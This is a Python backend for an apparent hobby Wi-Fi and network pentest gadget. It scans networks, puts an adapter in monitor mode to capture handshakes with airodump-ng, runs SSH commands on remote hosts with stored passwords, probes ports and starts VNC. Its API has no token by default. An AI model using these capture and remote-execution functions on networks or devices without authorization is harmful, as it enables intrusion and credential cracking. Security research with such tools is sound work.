#!/usr/bin/env python3
"""
H4CK3R T4M4G0TCH1 — backend for Libre Computer Renegade (Armbian / Debian).

Uses only the Python standard library: no pip, no Flask, no third-party code.
Web UI: web/index.html (plain HTML + CSS + JS).

Environment variables:
  TAMA_HOST       bind address           (default 0.0.0.0)
  TAMA_PORT       HTTPS bind port        (default 8000)
  TAMA_HTTP_PORT  extra plain HTTP port  (default 8111, 0 = disabled)
  TAMA_TOKEN      optional API token     (default: no token)
  TAMA_TLS_CERT   TLS certificate        (default: <root>/tls/cert.pem)
  TAMA_TLS_KEY    TLS private key        (default: <root>/tls/key.pem)
  TAMA_USER       Basic-auth user        (default: no browser prompt)
  TAMA_PASSWORD   Basic-auth password    (default: no browser prompt)
  TAMA_REALM      Basic-auth realm       (default: H4CK3R T4M4G0TCH1)
  TAMA_LOCAL_AUTH_BYPASS  trust loopback (default 1; use 0 to require auth there)
"""

from __future__ import annotations

import base64
import binascii
import hmac
import ipaddress
import json
import mimetypes
import os
import re
import shlex
import shutil
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from urllib.parse import parse_qs, quote, urlparse

import stego

ROOT = Path(__file__).resolve().parent
WEB_DIR = ROOT / "web"

HOST = os.environ.get("TAMA_HOST", "0.0.0.0")
PORT = int(os.environ.get("TAMA_PORT", "8000"))
HTTP_PORT = int(os.environ.get("TAMA_HTTP_PORT", "8111"))
TOKEN = os.environ.get("TAMA_TOKEN", "")
TAMA_TLS_CERT = os.environ.get("TAMA_TLS_CERT", str(ROOT / "tls" / "cert.pem"))
TAMA_TLS_KEY = os.environ.get("TAMA_TLS_KEY", str(ROOT / "tls" / "key.pem"))
TAMA_USER = os.environ.get("TAMA_USER", "")
TAMA_PASSWORD = os.environ.get("TAMA_PASSWORD", "")
TAMA_REALM = os.environ.get("TAMA_REALM", "H4CK3R T4M4G0TCH1")
LOCAL_AUTH_BYPASS = os.environ.get("TAMA_LOCAL_AUTH_BYPASS", "1").strip().lower() in (
    "1", "true", "yes", "on",
)
MAX_BODY = 16 * 1024 * 1024

ALLOWED_PATH_ROOTS = (
    "/opt/tamagotchi", "/root", "/tmp", "/mnt", "/media", "/home",
)
CAPTURE_DIR = Path("/tmp/tamagotchi-captures")
ATTACK_SCRIPT_DIR = Path("/tmp/tamagotchi-attacks")
HONEYPOT_PORTS = (23, 21, 80, 554)
HONEYPOT_EVENTS: list[dict] = []
HONEYPOT_LOCK = threading.Lock()
HONEYPOT_SERVERS: dict[int, tuple[socket.socket, threading.Thread, threading.Event]] = {}
HOME_DIR = Path("/root")
SESSION_SWITCH = Path(
    os.environ.get("TAMA_SESSION_SWITCH", "/usr/local/bin/tama-session-switch")
)
SESSION_MODE_FILE = Path(
    os.environ.get("TAMA_SESSION_MODE_FILE", "/run/tamagotchi/session-mode")
)


class ApiError(Exception):
    pass


# --------------------------------------------------------------------------- #
# Helpers
# --------------------------------------------------------------------------- #

def which(command: str) -> str | None:
    return shutil.which(command)


def run(command: list[str], timeout: int = 20, check: bool = True) -> str:
    try:
        proc = subprocess.run(
            command,
            stdout=subprocess.PIPE,
            stderr=subprocess.STDOUT,
            timeout=timeout,
        )
    except FileNotFoundError as exc:
        if check:
            raise ApiError(f"Команда не найдена: {command[0]}") from exc
        return f"команда не найдена: {command[0]}"
    except subprocess.TimeoutExpired as exc:
        if check:
            raise ApiError(f"Таймаут команды: {' '.join(command)}") from exc
        return "таймаут"

    text = proc.stdout.decode("utf-8", "replace").strip()
    if check and proc.returncode != 0:
        raise ApiError(
            f"{' '.join(command)}: код {proc.returncode}\n{text}"
        )
    return text


def as_int(value, default: int, low: int, high: int) -> int:
    try:
        number = int(value)
    except (TypeError, ValueError):
        return default
    return max(low, min(high, number))


def as_bool(value, default: bool = False) -> bool:
    if value is None:
        return default
    if isinstance(value, bool):
        return value
    return str(value).strip().lower() in ("1", "true", "yes", "on", "да")


def read_user_file(path: str) -> bytes:
    """Read a file only from a few safe directories (for path-based API use)."""
    try:
        resolved = Path(path).resolve()
    except OSError as exc:
        raise ApiError(f"Неверный путь: {exc}") from exc
    if not any(resolved.is_relative_to(Path(root).resolve()) for root in ALLOWED_PATH_ROOTS):
        raise ApiError("Путь вне разрешённых каталогов (/opt/tamagotchi, /root, /tmp, /mnt, /media, /home)")
    if not resolved.is_file():
        raise ApiError(f"Файл не найден: {resolved}")
    if resolved.stat().st_size > MAX_BODY:
        raise ApiError("Файл слишком большой (лимит 16 МБ)")
    return resolved.read_bytes()


def parse_multipart(body: bytes, content_type: str) -> tuple[dict, dict, dict]:
    match = re.search(r'boundary=(?:"([^"]+)"|([^;]+))', content_type, re.I)
    if not match:
        raise ApiError("Не найден boundary в multipart/form-data")
    boundary = (match.group(1) or match.group(2)).strip().encode()
    delimiter = b"--" + boundary

    fields: dict[str, str] = {}
    files: dict[str, bytes] = {}
    filenames: dict[str, str] = {}
    for part in body.split(delimiter)[1:]:
        if part.startswith(b"--"):
            break
        part = part.lstrip(b"\r\n")
        if part.endswith(b"\r\n"):
            part = part[:-2]
        headers, separator, payload = part.partition(b"\r\n\r\n")
        if not separator:
            continue
        head = headers.decode("latin-1")
        name_match = re.search(r'name="([^"]*)"', head, re.I)
        if not name_match:
            continue
        name = name_match.group(1)
        name_match_file = re.search(r'filename="([^"]*)"', head, re.I)
        if name_match_file:
            files[name] = payload
            filenames[name] = name_match_file.group(1)
        else:
            fields[name] = payload.decode("utf-8", "replace")
    return fields, files, filenames


# --------------------------------------------------------------------------- #
# Wireless
# --------------------------------------------------------------------------- #

def wifi_interfaces() -> list[str]:
    output = run(["iw", "dev"], check=False)
    return re.findall(r"^\s*Interface\s+(\S+)", output, re.M)


def _channel_from_freq(freq: str) -> str:
    try:
        value = int(freq)
    except (TypeError, ValueError):
        return "?"
    if 2400 <= value <= 2500:
        return str((value - 2407) // 5)
    if 5000 <= value <= 5900:
        return str((value - 5000) // 5)
    return str(value)


def parse_iw_scan(raw: str) -> list[dict]:
    networks: list[dict] = []
    current: dict = {}

    def flush() -> None:
        if current and current.get("ssid"):
            networks.append(current)

    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("BSS "):
            flush()
            mac = re.search(r"BSS ([0-9a-fA-F:]{17})", line)
            current = {"bss": mac.group(1) if mac else line.split()[1], "security": "OPEN"}
        elif line.startswith("freq:"):
            current["freq"] = line.split()[1] if len(line.split()) > 1 else "?"
        elif line.startswith("signal:"):
            parts = line.split()
            current["signal"] = parts[1] if len(parts) > 1 else "?"
        elif line.startswith("SSID:"):
            current["ssid"] = line[5:].strip() or "<hidden>"
        elif line.startswith("RSN:"):
            current["security"] = "WPA2"
        elif line.startswith("WPA:"):
            current["security"] = "WPA"
        elif line.startswith("WEP:"):
            current["security"] = "WEP"

    flush()
    return networks


def wireless_scan() -> str:
    interfaces = wifi_interfaces()
    if not interfaces:
        return (
            "Wi-Fi интерфейсов не найдено.\n"
            "У Renegade нет встроенного Wi-Fi — подключите USB Wi-Fi адаптер "
            "и проверьте: iw dev"
        )

    blocks = []
    for interface in interfaces:
        raw = run(["iw", "dev", interface, "scan"], timeout=30, check=False)
        networks = parse_iw_scan(raw)
        header = f"[{interface}] найдено сетей: {len(networks)}"
        if not networks:
            blocks.append(header + "\n" + (raw or "нет сетей"))
            continue
        lines = [header, "", f"{'SSID':<28} {'SIGNAL':>10} {'CH':>4}  SECURITY"]
        lines.append("-" * 60)
        for net in networks:
            ssid = net.get("ssid", "")[:28]
            signal = net.get("signal", "?")
            channel = _channel_from_freq(net.get("freq", ""))
            lines.append(
                f"{ssid:<28} {signal:>10} {channel:>4}  {net.get('security', 'OPEN')}"
            )
        blocks.append("\n".join(lines))
    return "\n\n".join(blocks)


def wireless_connect(data: dict) -> str:
    ssid = str(data.get("ssid") or "").strip()
    password = str(data.get("password") or "")
    interface = str(data.get("interface") or "").strip()
    if not ssid:
        raise ApiError("Укажите SSID")
    if '"' in ssid or "\\" in ssid:
        raise ApiError("В SSID нельзя использовать кавычки и обратные слеши")

    interfaces = wifi_interfaces()
    if not interfaces:
        raise ApiError(
            "Нет Wi-Fi интерфейса. Подключите USB Wi-Fi адаптер (iw dev пуст)."
        )
    if not interface:
        interface = interfaces[0]
    if interface not in interfaces:
        raise ApiError(f"Интерфейс {interface} не найден. Доступны: {', '.join(interfaces)}")

    steps: list[str] = []
    run(["ip", "link", "set", interface, "up"], check=False)
    run(["wpa_cli", "-i", interface, "terminate"], check=False)

    config_path = Path(f"/run/tamagotchi-wpa-{interface}.conf")
    if password:
        network_config = run(["wpa_passphrase", ssid, password], check=False)
        if not network_config:
            raise ApiError("Не найдена команда wpa_passphrase (пакет wpasupplicant)")
    else:
        network_config = (
            f'network={{\n\tssid="{ssid}"\n\tkey_mgmt=NONE\n}}\n'
        )
    config_path.write_text(
        "ctrl_interface=DIR=/run/wpa_supplicant GROUP=root\n"
        "update_config=1\n" + network_config + "\n",
        encoding="utf-8",
    )
    os.chmod(config_path, 0o600)
    steps.append(f"Конфиг: {config_path}")

    started = run(
        ["wpa_supplicant", "-B", "-i", interface, "-c", str(config_path),
         "-D", "nl80211,wext"],
        check=False,
    )
    steps.append("wpa_supplicant: " + (started or "запущен"))
    time.sleep(3)
    steps.append(
        "Статус:\n" + run(["wpa_cli", "-i", interface, "status"], check=False)
    )

    # systemd-networkd раздаёт адрес через DHCP только для wlan*.
    netconf = Path("/etc/systemd/network/99-tamagotchi-wlan.network")
    if not netconf.exists() or "DHCP=yes" not in netconf.read_text(encoding="utf-8"):
        netconf.parent.mkdir(parents=True, exist_ok=True)
        netconf.write_text(
            "[Match]\nName=wlan*\n\n[Network]\nDHCP=yes\n", encoding="utf-8"
        )
        steps.append(f"Создан {netconf} (DHCP для wlan*)")
    run(["networkctl", "reconfigure", interface], check=False)
    time.sleep(4)
    steps.append("Адрес:\n" + run(["ip", "-br", "addr", "show", interface], check=False))
    return "\n".join(steps)


def wireless_ping(data: dict) -> str:
    host = str(data.get("host") or "").strip()
    count = as_int(data.get("count"), 4, 1, 20)
    if not host:
        raise ApiError("Укажите host для ping")
    if host.startswith("-"):
        raise ApiError("Host не может начинаться с '-'")
    if not which("ping"):
        raise ApiError("Команда ping не найдена (пакет iputils-ping)")
    return run(
        ["ping", "-c", str(count), "-W", "2", host],
        timeout=count * 2 + 10,
        check=False,
    )


def _parse_iw_scan_detailed(raw: str) -> list[dict]:
    networks: list[dict] = []
    current: dict = {}
    block: list[str] = []

    def flush() -> None:
        if not current or not current.get("bssid"):
            return
        text = "\n".join(block)
        width = "20 MHz"
        match = re.search(r"VHT operation.*?Channel width: (\d)", text, re.S)
        if match:
            width = {
                "0": "20/40 MHz", "1": "80 MHz", "2": "160 MHz", "3": "80+80 MHz",
            }.get(match.group(1), "20 MHz")
        elif "secondary channel offset" in text.lower() and "no secondary" not in text.lower():
            width = "40 MHz"
        current["width"] = width
        current["wps"] = "YES" if ("WPS" in text or "00:50:f4" in text.lower()) else "NO"
        if "SAE" in text:
            current["security"] = "WPA3"
        networks.append(current)

    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("BSS "):
            flush()
            mac = re.search(r"BSS ([0-9a-fA-F:]{17})", line)
            current = {"bssid": mac.group(1) if mac else line.split()[1], "security": "OPEN"}
            block = [line]
            continue
        block.append(line)
        if line.startswith("freq:"):
            parts = line.split()
            current["freq"] = parts[1] if len(parts) > 1 else "?"
        elif line.startswith("signal:"):
            parts = line.split()
            current["signal"] = parts[1] if len(parts) > 1 else "?"
        elif line.startswith("SSID:"):
            current["ssid"] = line[5:].strip() or "<hidden>"
        elif line.startswith("RSN:"):
            current["security"] = "WPA2"
        elif line.startswith("WPA:"):
            current["security"] = "WPA"
        elif line.startswith("WEP:"):
            current["security"] = "WEP"

    flush()
    return networks


def wireless_detailed_scan(data: dict | None = None) -> str:
    if which("nmcli"):
        nmcli = run(
            ["nmcli", "-f", "BSSID,SSID,CHAN,FREQ,SIGNAL,SECURITY,WPS",
             "dev", "wifi", "list", "--rescan", "yes"],
            timeout=40,
            check=False,
        )
        if nmcli and "not running" not in nmcli.lower() and "error:" not in nmcli.lower():
            return "Источник: nmcli\n" + nmcli

    interfaces = wifi_interfaces()
    if not interfaces:
        return (
            "Wi-Fi интерфейсов не найдено.\n"
            "Подключите USB Wi-Fi адаптер и проверьте: iw dev"
        )

    blocks = []
    for interface in interfaces:
        raw = run(["iw", "dev", interface, "scan"], timeout=30, check=False)
        networks = _parse_iw_scan_detailed(raw)
        lines = [
            f"[{interface}] найдено: {len(networks)}  (источник: iw, nmcli недоступен)",
            "",
            f"{'BSSID':<18} {'SSID':<24} {'CH':>3} {'FREQ':>6} "
            f"{'SIGNAL':>10} {'SECURITY':<9} {'WPS':<4} WIDTH",
            "-" * 96,
        ]
        for net in networks:
            lines.append(
                f"{net.get('bssid', ''):<18} {net.get('ssid', '')[:24]:<24} "
                f"{_channel_from_freq(net.get('freq', '')):>3} "
                f"{net.get('freq', '?'):>6} {net.get('signal', '?'):>10} "
                f"{net.get('security', 'OPEN'):<9} {net.get('wps', 'NO'):<4} "
                f"{net.get('width', '20 MHz')}"
            )
        blocks.append("\n".join(lines))
    return "\n\n".join(blocks)


def wireless_capture(data: dict) -> dict:
    interface = str(data.get("interface") or "wlan0").strip()
    channel = as_int(data.get("channel"), 0, 0, 196)
    bssid = str(data.get("bssid") or "").strip()
    duration = as_int(data.get("duration"), 30, 5, 600)

    available = wifi_interfaces()
    if not available:
        raise ApiError("Нет Wi-Fi интерфейса — подключите адаптер с поддержкой monitor mode")
    if interface not in available:
        raise ApiError(f"Интерфейс {interface} не найден. Доступны: {', '.join(available)}")
    if not which("airodump-ng"):
        raise ApiError("Нужен airodump-ng: apt-get install -y aircrack-ng")

    CAPTURE_DIR.mkdir(parents=True, exist_ok=True)
    prefix = CAPTURE_DIR / f"hs-{time.strftime('%Y%m%d-%H%M%S')}"
    steps: list[str] = []

    run(["ip", "link", "set", interface, "down"], check=False)
    monitor = run(["iw", "dev", interface, "set", "monitor", "control"], check=False)
    steps.append("Режим monitor: " + (monitor or "включён"))
    run(["ip", "link", "set", interface, "up"], check=False)

    command = [
        "timeout", str(duration), "airodump-ng", "-w", str(prefix),
        "--write-interval", "1",
    ]
    if channel:
        command += ["-c", str(channel)]
    if bssid:
        command += ["--bssid", bssid]
    command += [interface]

    capture_output = run(command, timeout=duration + 20, check=False)

    run(["ip", "link", "set", interface, "down"], check=False)
    run(["iw", "dev", interface, "set", "type", "managed"], check=False)
    run(["ip", "link", "set", interface, "up"], check=False)
    steps.append("Интерфейс возвращён в режим managed")

    files = sorted(path.name for path in CAPTURE_DIR.glob(prefix.name + "*"))
    report = (
        f"Захват: {duration} с, интерфейс {interface}, "
        f"канал {channel or 'все'}, BSSID {bssid or 'любой'}\n"
        + "\n".join(steps)
        + "\n\n-- airodump-ng (конец вывода) --\n"
        + "\n".join(capture_output.splitlines()[-40:])
        + "\n\n-- Файлы --\n"
        + ("\n".join(files) if files else "Файлы не созданы — проверьте адаптер и канал")
        + "\n\nПроверка захвата: aircrack-ng <файл.cap>"
    )
    return {"output": report, "files": files}


def wireless_clients(data: dict) -> str:
    interface = str(data.get("interface") or "wlan0").strip()
    available = wifi_interfaces()
    if not available:
        raise ApiError("Нет Wi-Fi интерфейса — подключите адаптер")
    if interface not in available:
        raise ApiError(f"Интерфейс {interface} не найден. Доступны: {', '.join(available)}")

    raw = run(["iw", "dev", interface, "station", "dump"], check=False)
    if not raw:
        return (
            f"К {interface} никто не подключён (или интерфейс не в режиме AP).\n"
            "Для просмотра клиентов чужой точки используйте airodump-ng."
        )

    stations: list[dict] = []
    current: dict = {}
    for line in raw.splitlines() + ["END"]:
        line = line.strip()
        if line.startswith("Station "):
            if current:
                stations.append(current)
            current = {"mac": line.split()[1]}
            continue
        if ":" in line and current:
            key, _, value = line.partition(":")
            current[key.strip()] = value.strip()

    lines = [
        f"Клиенты {interface}: {len(stations)}",
        "",
        f"{'MAC':<18} {'SIGNAL':>10} {'CONNECTED':>12}  RX / TX bytes",
        "-" * 70,
    ]
    for station in stations:
        lines.append(
            f"{station.get('mac', ''):<18} {station.get('signal', '?'):>10} "
            f"{station.get('connected time', '?'):>12}  "
            f"{station.get('rx bytes', '?')} / {station.get('tx bytes', '?')}"
        )
    lines.append("")
    lines.append("-- сырой вывод iw --")
    lines.append(raw)
    return "\n".join(lines)


def wireless_link(data: dict) -> str:
    interface = str(data.get("interface") or "wlan0").strip()
    available = wifi_interfaces()
    if not available:
        return "Нет Wi-Fi интерфейса — подключите адаптер и проверьте: iw dev"
    if interface not in available:
        interface = available[0]
    output = run(["iw", "dev", interface, "link"], check=False)
    return f"[{interface}] " + (output or "не ассоциирован с точкой доступа")


# --------------------------------------------------------------------------- #
# USB
# --------------------------------------------------------------------------- #

def usb_list() -> str:
    blocks = []
    if which("lsusb"):
        blocks.append("-- lsusb --\n" + run(["lsusb"], check=False))
    else:
        devices = []
        base = Path("/sys/bus/usb/devices")
        if base.exists():
            for entry in sorted(base.iterdir()):
                vendor = entry / "idVendor"
                product = entry / "idProduct"
                if vendor.exists() and product.exists():
                    devices.append(
                        f"{entry.name}: {vendor.read_text().strip()}:"
                        f"{product.read_text().strip()}"
                    )
        blocks.append("-- USB (sysfs) --\n" + ("\n".join(devices) or "устройств нет"))

    blocks.append(
        "-- Блочные устройства --\n"
        + run(["lsblk", "-o", "NAME,PATH,TYPE,SIZE,MOUNTPOINTS,MODEL"], check=False)
    )
    return "\n\n".join(blocks)


def usb_mount_status() -> str:
    lines = ["-- Внешние монтирования --"]
    found = False
    try:
        mounts = Path("/proc/mounts").read_text(encoding="utf-8", errors="replace")
    except OSError as exc:
        mounts = ""
        lines.append(f"Не удалось прочитать /proc/mounts: {exc}")
    for line in mounts.splitlines():
        parts = line.split()
        if len(parts) < 4:
            continue
        source, target, fstype, options = parts[:4]
        if source.startswith("/dev/") and (
            target.startswith("/mnt")
            or target.startswith("/media")
            or target.startswith("/run/media")
        ):
            lines.append(f"{source:<22} -> {target:<28} [{fstype}] {options}")
            found = True
    if not found:
        lines.append("Внешние диски не смонтированы")

    lines.append("")
    lines.append("-- lsblk --")
    lines.append(run(["lsblk", "-o", "NAME,TYPE,SIZE,MOUNTPOINTS,MODEL"], check=False))
    lines.append("")
    lines.append("-- USB --")
    lines.append(run(["lsusb"], check=False) if which("lsusb") else "lsusb недоступен")
    return "\n".join(lines)


# --------------------------------------------------------------------------- #
# Remote access
# --------------------------------------------------------------------------- #

def _listening_ports() -> str:
    if which("ss"):
        return run(["ss", "-tulpn"], check=False)
    lines = ["ss недоступен, данные из /proc/net/tcp:"]
    for name in ("/proc/net/tcp", "/proc/net/tcp6"):
        try:
            content = Path(name).read_text(encoding="ascii", errors="replace")
        except OSError:
            continue
        for line in content.splitlines()[1:]:
            parts = line.split()
            if len(parts) < 4 or parts[3] != "0A":
                continue
            port = int(parts[1].split(":")[1], 16)
            lines.append(f"  {name}:{port}")
    return "\n".join(lines) if len(lines) > 1 else "Нет слушающих TCP-портов"


def remote_status() -> str:
    lines = ["-- Службы --"]
    for service in ("ssh", "sshd", "x11vnc"):
        state = run(["systemctl", "is-active", service], check=False)
        state = state.splitlines()[0] if state else "unknown"
        lines.append(f"{service:<10} {state}")
    lines.append("")
    lines.append("-- IP-адреса --")
    lines.append(run(["hostname", "-I"], check=False))
    lines.append("")
    lines.append("-- Слушающие порты --")
    lines.append(_listening_ports())
    lines.append("")
    lines.append("-- Инструменты --")
    lines.append(
        f"x11vnc: {'есть' if which('x11vnc') else 'не установлен'}, "
        f"ssh: {'есть' if which('ssh') else 'нет'}, "
        f"sshpass: {'есть' if which('sshpass') else 'нет'}, "
        f"vncviewer: {'есть' if which('vncviewer') else 'нет'}, "
        f"DISPLAY: {os.environ.get('DISPLAY', 'не задан')}"
    )
    return "\n".join(lines)


def _ensure_x_display(preferred: str = "") -> tuple[str, list[str]]:
    """Choose an X display; start Xvfb on a headless board when needed."""
    notes: list[str] = []
    display = preferred.strip()
    if not display:
        display = ":0" if Path("/tmp/.X11-unix/X0").exists() else ":99"
    if display.startswith(":") and not Path(f"/tmp/.X11-unix/{display[1:]}").exists():
        if which("Xvfb"):
            xvfb_log = open("/var/log/tamagotchi-xvfb.log", "ab")
            try:
                subprocess.Popen(
                    ["Xvfb", display, "-screen", "0", "1024x768x24", "-nolisten", "tcp"],
                    stdin=subprocess.DEVNULL,
                    stdout=xvfb_log,
                    stderr=subprocess.STDOUT,
                    start_new_session=True,
                )
            finally:
                xvfb_log.close()
            time.sleep(2)
            notes.append(f"Запущен виртуальный дисплей Xvfb {display}")
        else:
            notes.append(f"X-сервер {display} не найден и Xvfb не установлен")
    return display, notes


def remote_start_vnc(data: dict) -> str:
    if not which("x11vnc"):
        raise ApiError(
            "x11vnc не установлен. Выполните: apt-get update && apt-get install -y x11vnc"
        )

    existing = run(["pgrep", "-a", "x11vnc"], check=False)
    if existing:
        return "x11vnc уже запущен:\n" + existing

    display, notes = _ensure_x_display(
        str(data.get("display") or os.environ.get("DISPLAY") or "")
    )

    port = as_int(data.get("port"), 5900, 1024, 65535)
    password = str(data.get("password") or "")

    args = [
        "x11vnc", "-display", display, "-forever", "-shared",
        "-rfbport", str(port),
    ]
    if password:
        secret_dir = Path("/etc/tamagotchi")
        secret_dir.mkdir(parents=True, exist_ok=True)
        pass_file = secret_dir / "vnc.pass"
        pass_file.write_text(password + "\n", encoding="utf-8")
        os.chmod(pass_file, 0o600)
        args += ["-passwdfile", str(pass_file)]
    else:
        args += ["-localhost", "-nopw"]

    log_path = Path("/var/log/tamagotchi-vnc.log")
    try:
        log = open(log_path, "ab")
    except OSError:
        log = open(os.devnull, "ab")

    try:
        process = subprocess.Popen(
            args,
            stdin=subprocess.DEVNULL,
            stdout=log,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )
    except OSError as exc:
        raise ApiError(f"Не удалось запустить x11vnc: {exc}") from exc
    finally:
        log.close()

    time.sleep(2)
    alive = run(["pgrep", "-a", "x11vnc"], check=False)
    message = (
        f"x11vnc запущен (pid {process.pid}), display {display}, port {port}\n"
        + (alive or "Процесс не жив — проверьте лог и DISPLAY")
        + (("\n" + "\n".join(notes)) if notes else "")
        + f"\nЛог: {log_path}"
    )
    if not password:
        message += "\nВНИМАНИЕ: без пароля VNC слушает только localhost (-localhost)."
    return message


# --------------------------------------------------------------------------- #
# Remote access: connections FROM the board to other devices
# --------------------------------------------------------------------------- #

def remote_ssh_exec(data: dict) -> str:
    host = str(data.get("host") or "").strip()
    port = as_int(data.get("port"), 22, 1, 65535)
    user = str(data.get("user") or "").strip()
    password = str(data.get("password") or "")
    command = str(data.get("command") or "whoami; hostname; uptime").strip()
    if not host:
        raise ApiError("Укажите host удалённого устройства")
    if not which("ssh"):
        raise ApiError("Нужен openssh-client: apt-get install -y openssh-client")

    target = f"{user}@{host}" if user else host
    args = [
        "ssh", "-p", str(port),
        "-o", "StrictHostKeyChecking=accept-new",
        "-o", "ConnectTimeout=8",
        "-o", "NumberOfPasswordPrompts=1",
    ]
    if password:
        if not which("sshpass"):
            raise ApiError("Для входа по паролю нужен sshpass: apt-get install -y sshpass")
        args += ["-o", "PreferredAuthentications=password,keyboard-interactive,publickey"]
        args = ["sshpass", "-p", password] + args
    else:
        args += ["-o", "BatchMode=yes"]
    args += [target, command]

    output = run(args, timeout=45, check=False)
    return f"$ ssh {target}:{port} '{command}'\n" + (output or "(пустой вывод)")


def remote_probe(data: dict) -> str:
    host = str(data.get("host") or "").strip()
    port = as_int(data.get("port"), 22, 1, 65535)
    timeout = as_int(data.get("timeout"), 3, 1, 15)
    if not host:
        raise ApiError("Укажите host удалённого устройства")
    try:
        with socket.create_connection((host, port), timeout=timeout) as connection:
            connection.settimeout(2)
            try:
                banner = connection.recv(256).decode("utf-8", "replace").strip()
            except OSError:
                banner = ""
    except socket.gaierror as exc:
        raise ApiError(f"Не удалось разрешить имя {host}: {exc}") from exc
    except OSError as exc:
        return f"CLOSED / FILTERED  {host}:{port}\n{exc}"
    result = f"OPEN  {host}:{port}"
    return result + (f"\nBanner: {banner[:200]}" if banner else "\nБаннера нет")


def remote_vnc_view(data: dict) -> str:
    host = str(data.get("host") or "").strip()
    port = as_int(data.get("port"), 5900, 1, 65535)
    if not host:
        raise ApiError("Укажите host удалённого VNC-сервера")
    if not which("vncviewer"):
        raise ApiError(
            "Нужен tigervnc-viewer: apt-get install -y tigervnc-viewer"
        )

    display, notes = _ensure_x_display(
        str(data.get("display") or os.environ.get("DISPLAY") or "")
    )
    existing = run(["pgrep", "-a", "vncviewer"], check=False)
    if existing:
        return "vncviewer уже запущен:\n" + existing + (
            ("\n" + "\n".join(notes)) if notes else ""
        )

    args = [
        "vncviewer", "-display", display,
        "-geometry", "1024x768", f"{host}::{port}",
    ]
    log_path = Path("/var/log/tamagotchi-vncviewer.log")
    try:
        log = open(log_path, "ab")
    except OSError:
        log = open(os.devnull, "ab")
    try:
        process = subprocess.Popen(
            args,
            stdin=subprocess.DEVNULL,
            stdout=log,
            stderr=subprocess.STDOUT,
            start_new_session=True,
        )
    except OSError as exc:
        raise ApiError(f"Не удалось запустить vncviewer: {exc}") from exc
    finally:
        log.close()

    time.sleep(2)
    alive = run(["pgrep", "-a", "vncviewer"], check=False)
    return (
        f"vncviewer запущен (pid {process.pid}): {host}::{port} на {display}\n"
        + (alive or "Процесс не жив — проверьте лог")
        + (("\n" + "\n".join(notes)) if notes else "")
        + f"\nЛог: {log_path}\n"
        "Если сервер спросит пароль, введите его в VNC-клиенте; бэкенд пароли не хранит."
    )


# --------------------------------------------------------------------------- #
# System dashboard
# --------------------------------------------------------------------------- #

def _read_text(path: str) -> str:
    try:
        return Path(path).read_text(encoding="utf-8", errors="replace")
    except OSError:
        return ""


def _parse_cpu_stat(text: str) -> dict[str, int]:
    for line in text.splitlines():
        if not line.startswith("cpu "):
            continue
        try:
            fields = [int(value) for value in line.split()[1:]]
        except ValueError:
            continue
        if len(fields) < 4:
            continue
        idle = fields[3] + (fields[4] if len(fields) > 4 else 0)
        return {"idle": idle, "total": sum(fields)}
    return {"idle": 0, "total": 0}


def _cpu_snapshot() -> dict[str, int]:
    return _parse_cpu_stat(_read_text("/proc/stat"))


def _cpu_usage(interval: float = 0.35) -> float | None:
    first = _cpu_snapshot()
    if first["total"] <= 0:
        return None
    time.sleep(interval)
    second = _cpu_snapshot()
    total = second["total"] - first["total"]
    idle = second["idle"] - first["idle"]
    if total <= 0:
        return None
    return round(100.0 * (1.0 - idle / total), 1)


def _parse_meminfo(text: str) -> dict[str, int]:
    info: dict[str, int] = {}
    for line in text.splitlines():
        key, separator, value = line.partition(":")
        if not separator:
            continue
        match = re.search(r"\d+", value)
        if match:
            info[key] = int(match.group(0))
    return info


def _meminfo() -> dict[str, int]:
    return _parse_meminfo(_read_text("/proc/meminfo"))


def _mb(kilobytes: int) -> float:
    return round(kilobytes / 1024.0, 1)


def _gb_from_bytes(value: int) -> float:
    return round(value / (1024 ** 3), 2)


def _percent(used: int, total: int) -> float | None:
    if total <= 0:
        return None
    return round(100.0 * used / total, 1)


def _cpu_model() -> str:
    for line in _read_text("/proc/cpuinfo").splitlines():
        for prefix in ("model name", "Hardware", "Processor"):
            if line.startswith(prefix):
                value = line.partition(":")[2].strip()
                if value:
                    return value
    if which("lscpu"):
        for line in run(["lscpu"], check=False, timeout=10).splitlines():
            if line.startswith("Model name:"):
                value = line.partition(":")[2].strip()
                if value:
                    return value
    compatible = _read_text("/proc/device-tree/compatible").replace("\x00", " ").strip()
    if compatible:
        return compatible.split()[-1]
    return "?"


def _load_average() -> dict[str, float | None]:
    parts = _read_text("/proc/loadavg").split()
    result: dict[str, float | None] = {"1": None, "5": None, "15": None}
    for key, value in zip(("1", "5", "15"), parts[:3]):
        try:
            result[key] = float(value)
        except ValueError:
            pass
    return result


def _uptime_seconds() -> float | None:
    try:
        return float(_read_text("/proc/uptime").split()[0])
    except (ValueError, IndexError):
        return None


def _thermal_zones() -> list[dict]:
    zones: list[dict] = []
    base = Path("/sys/class/thermal")
    try:
        candidates = sorted(base.glob("thermal_zone*/temp"))
    except OSError:
        candidates = []
    for path in candidates:
        try:
            value = int(path.read_text().strip())
        except (OSError, ValueError):
            continue
        label_path = path.parent / "type"
        try:
            label = label_path.read_text().strip() or path.parent.name
        except OSError:
            label = path.parent.name
        zones.append({"name": label, "celsius": round(value / 1000.0, 1)})
    return zones


def _disk_usage(mount: str) -> dict | None:
    try:
        usage = shutil.disk_usage(mount)
    except OSError:
        return None
    return {
        "mount": mount,
        "total": usage.total,
        "used": usage.used,
        "free": usage.free,
        "total_gb": _gb_from_bytes(usage.total),
        "used_gb": _gb_from_bytes(usage.used),
        "free_gb": _gb_from_bytes(usage.free),
        "percent": _percent(usage.used, usage.total),
    }


def _network_interfaces() -> list[dict]:
    raw = run(["ip", "-4", "-o", "addr", "show"], check=False)
    addresses: dict[str, list[str]] = {}
    for line in raw.splitlines():
        match = re.match(r"^\d+:\s+(\S+)\s+inet\s+(\d+\.\d+\.\d+\.\d+/\d+)", line)
        if match:
            addresses.setdefault(match.group(1), []).append(match.group(2))

    interfaces: list[dict] = []
    try:
        entries = sorted(Path("/sys/class/net").iterdir())
    except OSError:
        entries = []
    for entry in entries:
        name = entry.name

        def sys_read(filename: str) -> str:
            try:
                return (entry / filename).read_text().strip()
            except OSError:
                return ""

        rx = sys_read("statistics/rx_bytes")
        tx = sys_read("statistics/tx_bytes")
        interfaces.append({
            "name": name,
            "state": sys_read("operstate") or "?",
            "mac": sys_read("address"),
            "addresses": addresses.get(name, []),
            "rx_bytes": int(rx) if rx.isdigit() else None,
